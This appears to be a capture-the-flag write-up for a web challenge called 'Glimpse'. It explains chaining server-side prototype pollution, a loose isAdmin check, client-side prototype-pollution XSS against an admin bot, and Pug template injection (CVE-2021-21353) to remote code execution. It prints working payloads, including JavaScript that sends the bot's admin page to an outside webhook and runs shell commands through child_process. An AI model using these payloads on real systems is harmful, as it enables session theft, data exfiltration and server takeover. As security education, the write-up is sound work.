# Glimpse

> Get 600 Aura points for an RCE

## Summary

black box chall with a hatsune miku theme, you register, choose a vibe and you get an "aura card". the users live in a plain object, that's how i ended up logging in as `valueOf` after giving `Object.prototype.valueOf` a password through /theme. a loose `== true` against `isAdmin=1` made me curator, and a curator can send miku's bot on a card with /report. the client js of the card has its own prototype pollution, so XSS in the bot, and the bot reads /admin for me then posts my patch on /admin/publish. that patch pollutes `Object.prototype.block`, Pug runs it at the next render, flag in /feed

![home](img/glimpse/screen1.png)

## Recon

there's not much, ten routes:

```text
/            home, pick a vibe
/login /register /logout
/theme       GET, dotted keys -> your session theme  (?accent=mint, ?channel.a.b=1 ...)
/profile/:u  renders the owner's stored aura card
/gallery     shows the one card miku "featured"
/feed        JSON manifest of the featured card + a global tick counter
/admin       {"error":"curator bot only"}  403
/report      {"error":"curators only"}     403
```

reading the 403s the path is clear enough, become curator, push an url to the bot with /report, and let the bot open /admin since it's the only one allowed. no CSP on any page, an `onerror` would just run

/theme cuts the query keys on the dots and merges the result in the session theme, it's the same merge than the client one i found in /js/profile.js:

```js
m:function(t,s){for(var k in s){if(['__proto__','prototype','constructor'].indexOf(k)!==-1)continue;if(s[k] instanceof Object&&k in t){Object.assign(s[k],_0x.m(t[k],s[k]))}}Object.assign(t||{},s);return t}
```

the same file also does `document.getElementById('badge').innerHTML = _s(_t.badgeName||'valueOf')`. a fallback called `valueOf`, in a prototype pollution chall? hard to not read it as a hint

## The curator gate

this gate cost me hours before anything worked:

- any segment named `__proto__`, `constructor` or `prototype` is renamed `__unsafe$...` by /theme, so adding a key on `Object.prototype` is off. i verified with json spaces, i sent `/theme?constructor.prototype.json%20spaces=5` and the /feed json stayed flat, no indent
- what the merge does do is walk into inherited functions. `/theme?valueOf.X=Y` resolves `themes[me].valueOf`, that's `Object.prototype.valueOf`, and writes `.X` on the function for the whole process. i can hang properties on the function then, but still not a data key on the prototype
- 66 names tried in `session.theme`, 403 all 66 times, the guard just doesn't look there. a `toString` trap on theme keys confirmed it, the home crashed in 500 while /report kept answering 403
- a JSON object as username lands in `session.user.username`, one level deeper than i wanted
- `__proto__` as login goes nowhere, the password has to be truthy

## Logging in as valueOf

the user store is what unlocked it. `users['valueOf']` resolves to the inherited function, and if you try to register a builtin name you get `taken=system` ("it already lives in the dictionary"). the password check is plaintext (the field is even called "secret word"), and properties on that function i can already write, so i gave it a password:

```http
GET /theme?valueOf.password=leekleek39
```

```http
POST /login
username=valueOf&password=leekleek39
```

```text
302 -> /      __USER__ = { username: "valueOf", isAdmin: false };
```

nothing special on my session here, the password sits on the actual function, any session reads the same one

## Curator with isAdmin=1

logged in, but `isAdmin` false, and it stayed false a long time whatever i wrote on the record. then justCTF 2025 "positive players" came back to me, nearly the same chall, with a `user.isAdmin == true` check. and js does that:

```text
"true" == true   ->  false
"1"    == true   ->  true
```

i had been sending `"true"` the whole time lol. `1` then:

```http
GET /theme?valueOf.password=leekleek39&valueOf.isAdmin=1&valueOf.curator=1&valueOf.isCurator=1
POST /login  username=valueOf&password=leekleek39
GET /
```

```text
__USER__ = { username: "valueOf", isAdmin: true };
```

/report changed its answer, no more "curators only":

```http
POST /report   {"url":"http://localhost:3000/"}
```

```text
{"error":"must be a card on this site"}   400
```

## XSS in the bot

once you're curator the home grows a "curator corner", and the form in it tells you the format it expects:

```html
<form class="row-form" method="POST" action="/report">
  <input class="field-input" name="url" placeholder="/profile/somebody" required>
```

![curator corner](img/glimpse/screen2.png)

a relative path. and i was sending full urls since the beginning, so i registered a card and reported that instead:

```http
POST /report   url=/profile/cardz39
```

```text
{"ok":true}   200
```

now the XSS, it's the client merge of profile.js again. with a `#theme=` fragment i pollute `Object.prototype.valueOf.html` in the page, and the badge drops that in innerHTML. the `#` survives /report, the bot receives the full string with the fragment. here on a normal profile, the broken image is my injection:

![client prototype pollution in profile.js](img/glimpse/screen3.png)

first payloads, nothing happened. the `onerror` value has no quotes around it, it stops at the first space or `>`, and any `=>` carries a `>`. `eval(atob('...'))` contains neither one:

```text
/profile/cardz39#theme={"valueOf":{"html":"<img src=x onerror=eval(atob('<base64 of the js below>'))>"}}
```

inside the base64 there's a fetch of /admin with the cookies of the bot, and the page goes to my webhook:

```js
fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>{fetch('https://webhook.site/<token>/admin-post',{method:'POST',mode:'no-cors',body:t});new Image().src='https://webhook.site/<token>/admin-get?d='+encodeURIComponent(t.slice(0,3500))}).catch(e=>{new Image().src='https://webhook.site/<token>/err?e='+encodeURIComponent(''+e)})
```

what landed on the webhook was the curator console:

```text
POST /admin/publish
{ "status": "...", "channel": "...", "card": { "accent": "..." } }

the patch is deep-merged into the live card config and re-rendered with Pug to /feed.
Top-level keys __proto__, constructor, and prototype are rejected. Nested keys are merged recursively.
```

## Pug RCE

/admin/publish is for the bot only, fine, my js already runs in the bot. and the console says itself that `constructor` is rejected at the top level only, one level down nobody checks: `card.constructor` is `Object`, `card.constructor.prototype` is `Object.prototype`, and `block` lands on the prototype:

```json
{"card":{"constructor":{"prototype":{"block":{"type":"Text","line":"<JS>","val":""}}}}}
```

at the next render that's the debug line gadget, CVE-2021-21353, still alive on pug 3.0.x. `compileDebug` is on, Pug copies `;pug_debug_line = <block.line>;` raw in the compiled function, so `line` is code. i make it append the flag to `pug_html` and read it in /feed. second payload, again the `eval(atob())` trick, decoded:

```js
(async()=>{var p=`{"status":"glowing","channel":"daily","card":{"accent":"sakura","constructor":{"prototype":{"block":{"type":"Text","line":"pug_html=pug_html+' FLAG['+(process.env.FLAG||'')+']['+process.mainModule.require('child_process').execSync('cat /flag* /app/flag* /src/flag* /flag /flag.txt /app/flag.txt /src/flag.txt 2>/dev/null || true').toString()+']'","val":""}}}}}`;await fetch('/admin/publish',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json'},body:p});await new Promise(r=>setTimeout(r,2000));var f=await fetch('/feed',{credentials:'include'}).then(r=>r.text());new Image().src='https://webhook.site/<token>/rce?q='+encodeURIComponent(f.slice(0,1800));fetch('https://webhook.site/<token>/rce',{method:'POST',mode:'no-cors',body:f});})();
```

don't drop the `|| true`, one missing path and cat exits non zero, execSync throws, render is dead. and `Object.prototype.block` stays polluted in the node process, every /feed after that one carries it:

```text
FLAG[][nite{...}nite{...}]
```

![feed with the flag](img/glimpse/screen4.png)

/gallery has it too, on the featured card:

![gallery with the flag](img/glimpse/screen5.png)